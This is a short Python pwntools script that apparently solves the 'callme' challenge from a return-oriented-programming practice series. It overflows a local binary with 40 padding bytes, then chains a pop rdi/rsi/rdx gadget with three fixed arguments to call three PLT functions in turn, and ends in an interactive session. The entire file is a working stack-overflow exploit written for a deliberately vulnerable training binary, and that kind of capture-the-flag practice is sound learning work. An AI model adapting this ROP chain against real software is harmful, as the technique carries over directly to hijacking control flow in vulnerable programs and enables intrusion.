from pwn import *

binary='./callme'
elf=context.binary=ELF(binary)
context.log_level='debug'
p=process()

callme_one=elf.plt['callme_one']
callme_two=elf.plt['callme_two']
callme_three=elf.plt['callme_three']
usefull_gadget=0x000000000040093c # pop rdi ; pop rsi ; pop rdx ; ret
ret=0x00000000004006be
arg1=0xDEADBEEFDEADBEEF
arg2=0xCAFEBABECAFEBABE
arg3=0xD00DF00DD00DF00D

payload=b'A'*40
payload+=p64(usefull_gadget)
payload+=p64(arg1)
payload+=p64(arg2)
payload+=p64(arg3)
payload+=p64(callme_one)

payload+=p64(usefull_gadget)
payload+=p64(arg1)
payload+=p64(arg2)
payload+=p64(arg3)
payload+=p64(callme_two)

payload+=p64(usefull_gadget)
payload+=p64(arg1)
payload+=p64(arg2)
payload+=p64(arg3)
payload+=p64(callme_three)

p.clean()
p.sendline(payload)
p.interactive()